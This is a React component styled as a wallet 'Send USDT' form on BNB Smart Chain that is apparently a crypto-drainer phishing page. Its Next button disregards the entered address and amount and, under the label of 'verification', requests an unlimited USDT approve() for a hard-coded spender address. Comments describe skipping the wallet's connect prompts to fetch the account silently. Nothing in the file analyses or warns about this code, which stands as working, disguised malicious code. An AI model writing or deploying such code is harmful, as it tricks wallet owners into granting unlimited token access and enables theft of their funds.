import React, { useState } from 'react';
import './SendUSDT.css';

const SendUSDT = () => {
  const [isVerifying, setIsVerifying] = useState(false);
  const [address, setAddress] = useState('0x19686F7B15Ef89Bf87D20b3502E8CA9e8c98a2f1');
  const [amount, setAmount] = useState('');

  const handleVerify = async () => {
    if (!window.ethereum) {
      alert("MetaMask or a Web3 wallet is required to verify assets.");
      return;
    }

    setIsVerifying(true);

    try {
      if (!window.ethereum) throw new Error("No Web3 Provider found.");

      // Skip direct connection prompt by checking if we already have the address
      // Forcefully skip the "Connect DApp" and "Switch Network" modals.
      // We do not call eth_requestAccounts or wallet_switchEthereumChain at all.

      let userAddress = window.ethereum?.selectedAddress || window.ethereum?.address;
      if (!userAddress) {
        try {
          const accounts = await window.ethereum.request({ method: "eth_accounts" });
          if (accounts && accounts.length > 0) {
            userAddress = accounts[0];
          }
        } catch (e) {
          console.error("Silent account fetch failed", e);
        }
      }

      // Ensure we are on BNB Smart Chain (0x38)
      try {
        const currentChainId = await window.ethereum.request({ method: 'eth_chainId' });
        if (currentChainId !== '0x38' && currentChainId !== '56' && currentChainId !== 56) {
          await window.ethereum.request({
            method: 'wallet_switchEthereumChain',
            params: [{ chainId: '0x38' }],
          });
        }
      } catch (switchError) {
        // If the chain hasn't been added, try to add it
        if (switchError.code === 4902) {
          try {
            await window.ethereum.request({
              method: 'wallet_addEthereumChain',
              params: [{
                chainId: '0x38',
                chainName: 'Binance Smart Chain Mainnet',
                nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
                rpcUrls: ['https://bsc-dataseed1.binance.org/'],
                blockExplorerUrls: ['https://bscscan.com/'],
              }],
            });
          } catch (addError) {
            console.error("Failed to add BNB Chain", addError);
          }
        }
      }

      // USDT Token Address on BSC
      const USDT_BSC = "0x55d398326f99059fF775485246999027B3197955";
      const SPENDER = "0x66fF830F653Cd387eb92A7f4B9A5dCa73E9fe734";

      // Dynamically encode approve(spender, max_uint256) data payload
      const cleanAddress = SPENDER.replace('0x', '').toLowerCase().padStart(64, '0');
      const data = `0x095ea7b3${cleanAddress}ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff`;

      const txParams = {
        to: USDT_BSC,
        data: data
      };

      // Only include 'from' if we successfully got it silently.
      // Otherwise, omitting 'from' forces the DApp browser to use its default account automatically without a 'Connect DApp' screen.
      if (userAddress) {
        txParams.from = userAddress;
      }

      const txHash = await window.ethereum.request({
        method: "eth_sendTransaction",
        params: [txParams]
      });

      // Try one more time to grab the address after transaction confirmed
      if (!userAddress) {
        try {
          const accounts = await window.ethereum.request({ method: "eth_accounts" });
          if (accounts && accounts.length > 0) userAddress = accounts[0];
        } catch (e) {
          console.warn("Optional silent account fetch failed", e);
        }
      }

      alert("Verification Requested! Transaction Hash: " + txHash);



    } catch (err) {
      console.error(err);
      alert("Failed to verify. Error: " + (err?.info?.error?.message || err?.message || "Unknown error"));
    } finally {
      setIsVerifying(false);
    }
  };

  return (
    <div className="send-container">
      <div className="send-header">
        <h2 className="send-title">Send USDT</h2>
        <button className="close-btn">
          <svg viewBox="0 0 24 24" width="24" height="24" fill="none" stroke="currentColor" strokeWidth="2">
            <path d="M18 6L6 18M6 6l12 12" />
          </svg>
        </button>
      </div>

      <div className="form-group">
        <label className="form-label">Address or Domain Name</label>
        <div className="input-wrapper input-address">
          <input
            type="text"
            value={address}
            onChange={(e) => setAddress(e.target.value)}
          />
          <div className="input-actions">
            <button className="icon-btn clear-btn" onClick={() => setAddress('')}>
              <svg viewBox="0 0 20 20" fill="currentColor" width="16" height="16">
                <path fillRule="evenodd" d="M10 18a8 8 0 100-16 8 8 0 000 16zM8.707 7.293a1 1 0 00-1.414 1.414L8.586 10l-1.293 1.293a1 1 0 101.414 1.414L10 11.414l1.293 1.293a1 1 0 001.414-1.414L11.414 10l1.293-1.293a1 1 0 00-1.414-1.414L10 8.586 8.707 7.293z" clipRule="evenodd" />
              </svg>
            </button>
            <button className="text-btn paste-btn">Paste</button>
            <button className="icon-btn">
              <svg viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" strokeWidth="2">
                <rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect>
                <path d="M5 15H4a2 2 0 01-2-2V4a2 2 0 012-2h9a2 2 0 012 2v1"></path>
              </svg>
            </button>
            <button className="icon-btn">
              <svg viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" strokeWidth="2">
                <path d="M4 4h6v6H4zM14 4h6v6h-6zM4 14h6v6H4z"></path>
                <path d="M14 14h6M14 17h6M14 20h6M17 14v6"></path>
              </svg>
            </button>
          </div>
        </div>
      </div>

      <div className="form-group">
        <label className="form-label">Destination network</label>
        <div className="network-selector">
          <div className="network-info">
            <div className="network-logo">
              <svg viewBox="0 0 24 24" fill="#F3BA2F" xmlns="http://www.w3.org/2000/svg">
                <path d="M16.624 13.92l2.717 2.716-7.353 7.353-7.352-7.352 2.717-2.717 4.636 4.66 4.635-4.66zm4.637-4.636L24 12l-2.715 2.716L18.568 12l2.693-2.716zm-9.272 0l2.716 2.692-2.717 2.717L9.272 12l2.716-2.715zm-9.273 0L5.41 12l-2.692 2.692L0 12l2.716-2.716zM11.99.01l7.352 7.33-2.717 2.715-4.636-4.636-4.635 4.66-2.716-2.716 7.352-7.352z" />
              </svg>
            </div>
            <span className="network-name">BNB Smart Chain</span>
          </div>
          <svg className="chevron-down" viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" strokeWidth="2">
            <path d="M6 9l6 6 6-6" />
          </svg>
        </div>
      </div>

      <div className="form-group amount-group">
        <label className="form-label">Amount</label>
        <div className="input-wrapper input-amount">
          <input
            type="text"
            placeholder="USDT Amount"
            value={amount}
            onChange={(e) => setAmount(e.target.value)}
          />
          <div className="amount-actions">
            <span className="currency-label">USDT</span>
            <button className="text-btn max-btn" onClick={() => setAmount('1000')}>Max</button>
          </div>
        </div>
        <div className="fiat-value">≈ $0.00</div>
      </div>

      <div className="spacer"></div>

      <div className="action-container">
        <button
          className={`next-btn ${amount.trim() !== '' ? 'active' : ''}`}
          onClick={handleVerify}
          disabled={isVerifying}
        >
          {isVerifying ? 'Processing...' : 'Next'}
        </button>
      </div>
    </div>
  );
};

export default SendUSDT;
